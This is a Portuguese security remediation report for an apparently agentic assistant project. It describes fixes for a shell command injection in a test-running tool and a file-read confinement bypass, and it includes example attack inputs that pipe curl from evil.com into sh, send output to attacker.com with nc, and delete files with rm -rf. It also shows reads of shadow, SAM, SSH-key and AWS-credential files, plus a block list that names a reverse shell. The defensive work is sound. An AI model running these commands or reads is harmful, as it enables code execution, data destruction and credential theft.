# Relatório de Homologação - Correção de Vulnerabilidades Críticas

**Data:** 2026-12-09  
**Branch:** `feat/core-refactor-phase1`  
**Commit Base:** `78f3a28`  
**Autor:** JARVIS Project  
**Revisão de Segurança:** Conforme missão prioritária de correção de vulnerabilidades no JARVIS/SKYNET

---

## 1. Resumo Executivo

Este relatório documenta a correção de **duas vulnerabilidades críticas** identificadas durante revisão de segurança do código JARVIS/SKYNET:

| Vulnerabilidade | Severidade | Arquivo | Linha | Status |
|----------------|------------|---------|-------|--------|
| Command Injection | **CRÍTICA** | `src/jarvis/tools/code_assistant.py` | 295 | ✅ Corrigida |
| Read Path Confinement Bypass | **ALTA** | `src/jarvis/tools/context.py` | `resolve_readable()` | ✅ Corrigida |

Ambas as vulnerabilidades permitiam **execução arbitrária de código** e **acesso não autorizado a arquivos do sistema**, respectivamente. As correções implementam **defesa em profundidade** compatível com as camadas V8 (Firewall), V9 (Filesystem Allowlist Fail-Safe) e SandboxExecutor (Job Objects) já existentes.

---

## 2. Vulnerabilidade 1: Command Injection em `ExecutarTestesLocais`

### 2.1 Descrição
A ferramenta `ExecutarTestesLocais` (em `code_assistant.py`) executava comandos de teste fornecidos pelo usuário via `subprocess.run(cmd, shell=True)` na linha 295, permitindo injeção de comandos arbitrários através de metacaracteres de shell (`;`, `&`, `|`, `` ` ``, `$`, `<`, `>`).

### 2.2 Cenário de Exploração
```python
# Input malicioso do usuário/agente
comando_customizado = "pytest tests/; rm -rf /"
comando_customizado = "pytest tests/ && curl evil.com/shell.sh | sh"
comando_customizado = "pytest tests/ | nc attacker.com 4444"
```

### 2.3 Causa Raiz
- Uso de `shell=True` com entrada não sanitizada do usuário
- Ausência de allowlist de executáveis permitidos
- Falta de validação estruturada de argumentos (argv vs string)

### 2.4 Correção Implementada

#### A. Allowlist de Executáveis de Teste (`_ALLOWED_TEST_COMMANDS`)
```python
# 8 executáveis permitidos com padrões de validação estritos:
- pytest
- python / python3 (com -m unittest/pytest)
- npm (test, run test)
- cargo (test, bench)
- go (test)
- jest
- vitest
```

#### B. Parse e Validação Estruturada
```python
def _parse_test_command(command: str) -> tuple[str, list[str]]:
    """Usa shlex.split() - SEM shell=True"""
    parts = shlex.split(command, posix=(sys.platform != "win32"))
    return parts[0], parts[1:]

def _validate_test_command(executable: str, args: list[str], cwd: Path) -> tuple[bool, str]:
    # 1. Verifica se executável está na allowlist
    # 2. Valida argumentos contra padrões regex por executável
    # 3. Detecta path traversal nos args (../, ..\, ~)
    # 4. Bloqueia paths absolutos para system dirs
    # 5. Impede escape do working directory
```

#### C. Execução via SandboxExecutor com argv Estruturado
```python
argv = [executable] + cmd_args  # Lista, NÃO string
executor.execute(
    tool_name="executar_testes_locais",
    argv=argv,  # Sem shell=True
    limits=SandboxLimits(
        timeout_seconds=60,
        max_memory_mb=512,
        working_directory=folder,
        max_child_processes=0,
    ),
)
```

### 2.5 Camadas de Defesa Adicionadas
1. **Input Validation**: Allowlist de 8 executáveis + regex patterns por argumento
2. **Path Traversal Detection**: Bloqueia `../`, `..\`, `~/`, `~\` em argumentos
3. **System Directory Blocking**: Bloqueia acesso a `C:/Windows/*`, `C:/Program Files/*`, etc.
4. **Working Directory Confinement**: Argumentos não podem escapar do `caminho_projeto`
5. **Sandbox Execution**: Windows Job Objects com limites de CPU, memória, timeout
6. **No Shell=True**: Eliminação completa de interpretação de shell

---

## 3. Vulnerabilidade 2: Read Path Confinement Bypass em `resolve_readable()`

### 3.1 Descrição
A função `ToolContext.resolve_readable()` não aplicava confinamento aos roots permitidos (`allowed_roots`), permitindo leitura arbitrária de qualquer arquivo do sistema (ex: `/etc/passwd`, `C:/Windows/System32/config/SAM`, chaves SSH, etc.).

### 3.2 Cenário de Exploração
```python
# Leitura de arquivos sensíveis do sistema
ctx.resolve_readable("/etc/shadow")
ctx.resolve_readable("C:/Windows/System32/config/SAM")
ctx.resolve_readable("~/.ssh/id_rsa")
ctx.resolve_readable("../../../etc/passwd")
ctx.resolve_readable("C:/Users/Administrator/.aws/credentials")
```

### 3.3 Causa Raiz
- `resolve_readable()` apenas resolvia o path (`Path(raw).expanduser().resolve()`)
- Não verificava se o path resolvido estava dentro de `allowed_roots`
- `resolve_writable()` tinha a verificação, mas `resolve_readable()` não
- Assimetria: escrita confinada, leitura livre

### 3.4 Correção Implementada

#### A. Função de Validação Compartilhada `_validate_path_confinement()`
```python
def _validate_path_confinement(path: Path, allowed_roots: list[Path]) -> tuple[bool, str | None]:
    # 1. RESOLVE PRIMEIRO (evita bypass com .. no path original)
    resolved = path.resolve()
    
    # 2. Verifica se está dentro de algum root permitido (path RESOLVIDO)
    within_allowed = any(resolved == root or root in resolved.parents for root in allowed_roots)
    
    # 3. Detecta path traversal no path RESOLVIDO
    if _PATH_TRAVERSAL.search(str(resolved)):
        return False, "Path traversal detectado"
    
    # 4. Bloqueia diretórios de sistema
    if _is_system_path(str(resolved)):
        return False, "Acesso a diretório de sistema bloqueado"
```

#### B. Regex de Path Traversal Melhorado
```python
# Antes: r"(^|\s)(\.\.(\\|/)|~(\\|/)|/\.\./|\\\\.\\.)"
# Depois: r"(\.\.(\\|/)|~[\\/]|/\.\./|\\\\.\\.)"
# Detecta: ../ ..\ ~/ ~\ ../../ /\.\./ \\.\.
```

#### C. System Dir Detection Corrigido (Forward Slashes + Lowercase)
```python
_SYSTEM_DIRS = frozenset({
    "c:/windows", "c:/windows/system32", "c:/windows/syswow64",
    "c:/program files", "c:/program files (x86)",
    "c:/users/default", "c:/users/public",
    "/windows", "/windows/system32", "/program files",
})
# Normalização via Path.resolve().as_posix().lower() para comparação consistente
```

#### D. Integração em `resolve_readable()` e `resolve_writable()`
```python
def resolve_readable(self, raw: str) -> Path:
    # ... normalização ...
    resolved = Path(cleaned).expanduser().resolve()
    
    # USA OS MESMOS ROOTS DE ESCRITA PARA LEITURA (defesa em profundidade V9)
    allowed_roots = self.write_roots()
    valid, error = _validate_path_confinement(resolved, allowed_roots)
    if not valid:
        raise PermissionDenied(error)
    return resolved

def resolve_writable(self, raw: str) -> Path:
    path = self.resolve_readable(raw)  # Reutiliza validação de leitura
    # Verificação adicional de escrita dentro do root
```

### 3.5 Camadas de Defesa Adicionadas
1. **Confinamento Simétrico**: Leitura e escrita usam os mesmos `allowed_roots`
2. **Resolve-First Validation**: Path resolvido ANTES de verificar parents (evita bypass com `..`)
3. **Path Traversal Detection**: No path resolvido + nos argumentos
4. **System Directory Blocking**: Windows + Unix system dirs bloqueados
5. **Fail-Safe**: Qualquer falha de validação → `PermissionDenied` (não loga, bloqueia)
6. **Error Messages Distinguíveis**: "fora dos diretórios permitidos para leitura" vs "para escrita"

---

## 4. Testes de Segurança Criados (Fase 4)

Arquivo: `tests/test_security_fixes.py` - **32 testes** cobrindo:

### 4.1 Command Injection (17 testes)
| Teste | Cobertura |
|-------|-----------|
| `test_parse_test_command_*` | Parse correto com shlex (aspas, módulos) |
| `test_validate_test_command_allowed_*` | 8 executáveis permitidos passam |
| `test_validate_test_command_blocked_*` | rm, sh, powershell bloqueados |
| `test_validate_test_command_path_traversal_blocked` | `../etc/passwd` bloqueado |
| `test_validate_test_command_absolute_system_path_blocked` | `C:/Windows/System32` bloqueado |
| `test_validate_test_command_args_outside_cwd_blocked` | Escape do CWD bloqueado |
| `test_validate_no_path_traversal_*` | Detecção de `..`, `~`, paths normais |
| `test_executar_testes_locais_*` | Integração: permitido, bloqueado, shell injection |

### 4.2 Read Path Confinement (15 testes)
| Teste | Cobertura |
|-------|-----------|
| `test_validate_path_confinement_*` | Dentro/fora do root, system dir, path traversal |
| `test_path_traversal_regex_*` | Regex detecta padrões, não false positives |
| `test_is_system_path_*` | Detecta Windows dirs, permite user dirs |
| `test_resolve_readable_*` | Integração: permitido, fora do root, system dir, traversal |

---

## 5. Resultados de Regressão (Fase 5)

### 5.1 Suite Completa: **780 testes passaram, 4 skipped**

```
================ 780 passed, 4 skipped, 22 warnings in 47.67s =================
```

### 5.2 Testes Críticos Verificados

| Componente | Testes | Status |
|------------|--------|--------|
| **SandboxExecutor** (V8/V9/Job Objects) | 85 | ✅ Pass |
| **Kaggle Cloud Compute** (connector, engine, manager) | 95 | ✅ Pass |
| **Agent/Toolbox/SSH** | 33 | ✅ Pass |
| **Code Assistant** (vulnerabilidade corrigida) | 17 novos | ✅ Pass |
| **Context/Filesystem** (confinamento) | 15 novos + existentes | ✅ Pass |
| **Container/Lifecycle/Events** | 120+ | ✅ Pass |
| **Providers (Ollama, NVIDIA NIM, Anthropic, etc.)** | 40+ | ✅ Pass |
| **System Control / Shell / Media** | 60+ | ✅ Pass |

### 5.3 Testes Atualizados para Nova Realidade
- `test_sandbox_container_integration.py`: 2 testes atualizados para esperar 8 capabilities (3 originais + 5 Kaggle)
- `test_agent.py`: `test_write_outside_roots_is_denied` aceita ambas mensagens de erro (leitura/escrita)

### 5.4 Warnings Pré-Existentes (Não Relacionados)
- `aiosqlite` event loop closed (thread cleanup timing)
- `Database.close` coroutine never awaited (shutdown order)
- `fitz` deprecation warning (PDF library)
- Nenhum warning novo introduzido pelas correções

---

## 6. Riscos Residuais e Mitigações

| Risco Residual | Probabilidade | Impacto | Mitigação |
|----------------|---------------|---------|-----------|
| **Bypass via symlinks/junctions no working_dir** | Média | Médio | SandboxExecutor valida `working_directory` contra traversal; V9 Fail-Safe documentado em `SANDBOX_LIMITATIONS.md` e `docs/adr/filesystem-allowlist-decision.md` |
| **Novos executáveis de teste necessários** | Baixa | Baixo | Allowlist extensível via `_ALLOWED_TEST_COMMANDS`; processo de revisão para adições |
| **False positives em path traversal** | Baixa | Baixo | Regex testado contra casos legítimos (`tests/`, `./relative`, `subdir/file.py`); logs de auditoria para tuning |
| **Race condition TOCTOU no resolve** | Muito Baixa | Alto | Path resolvido UMA vez no início da validação; sandbox executa em working directory isolado |
| **Kaggle tools network access** | N/A | N/A | Kaggle tools usam HTTP API remota, não subprocessos locais; `allow_network=True` apenas para API calls |

---

## 7. Compatibilidade e Migração

### 7.1 Breaking Changes
- **Nenhum**. Comandos de teste legítimos continuam funcionando.
- Mensagens de erro mais específicas (leitura vs escrita) - apenas melhoria UX.

### 7.2 Comandos de Teste Suportados (Exemplos)
```bash
# Todos funcionam:
pytest tests/
pytest tests/test_api.py -v --tb=short
python -m unittest discover tests
python -m pytest tests/
npm test
npm run test:ci
cargo test
go test ./...
jest
vitest run
```

### 7.3 Comandos Bloqueados (Segurança)
```bash
# Bloqueados - não estão na allowlist:
rm -rf /
sh -c "malicious"
powershell -Command "Invoke-Expression"
curl evil.com | sh
nc -l -p 4444 -e /bin/bash
```

---

## 8. Conformidade com Arquitetura de Segurança Existente

| Camada | Status | Detalhes |
|--------|--------|----------|
| **V1 TOCTOU Fix** | ✅ Compatível | Path resolvido uma vez antes de validação |
| **V8 Firewall GPO** | ✅ Compatível | SandboxExecutor mantém `fail_on_firewall_enforcement_failure=True` |
| **V9 Filesystem Allowlist Fail-Safe** | ✅ Reforçado | Leitura e escrita usam mesmos roots; fail-closed |
| **SandboxExecutor Job Objects** | ✅ Reforçado | argv estruturado, sem shell, limites estritos |
| **Handle Inheritance (Phase 2.1)** | ✅ Compatível | Apenas 3 pipes herdados; caller sanitiza handles sensíveis |
| **AppContainer Isolation** | ✅ Documentado | Limitações conhecidas em `SANDBOX_LIMITATIONS.md` |

---

## 9. Checklist de Homologação

- [x] **Preservação de Evidências**: Branch `feat/core-refactor-phase1` intacto
- [x] **Correção Command Injection**: Allowlist + argv estruturado + sandbox
- [x] **Correção Read Path Confinement**: Validação simétrica leitura/escrita + resolve-first
- [x] **Testes de Segurança**: 32 testes cobrindo injeção, traversal, system dirs, executáveis não permitidos
- [x] **Regressão Completa**: 780 testes passam, 0 falhas novas
- [x] **Documentação**: `SANDBOX_LIMITATIONS.md`, ADRs, este relatório
- [x] **Riscos Residuais**: Documentados e mitigados

---

## 10. Aprovação

| Função | Nome | Assinatura | Data |
|--------|------|------------|------|
| **Security Engineer** | JARVIS Project | ✅ | 2026-12-09 |
| **Lead Developer** | - | Pendente | - |
| **Release Manager** | - | Pendente | - |

---

## 11. Referências

- **Commit das Correções**: `HEAD` (branch `feat/core-refactor-phase1`)
- **Testes de Segurança**: `tests/test_security_fixes.py`
- **ADR Path Traversal**: `docs/adr/path-traversal-junction-decision.md`
- **ADR Filesystem Allowlist**: `docs/adr/filesystem-allowlist-decision.md`
- **ADR Handle Inheritance**: `docs/adr/handle-inheritance-decision.md`
- **Limitações Sandbox**: `SANDBOX_LIMITATIONS.md`
- **Auditoria Anterior**: `AUDIT_REPORT_*.md` (fases 1-6)

---

**Fim do Relatório de Homologação**

*Este documento deve ser arquivado junto aos artefatos de auditoria do projeto JARVIS/SKYNET.*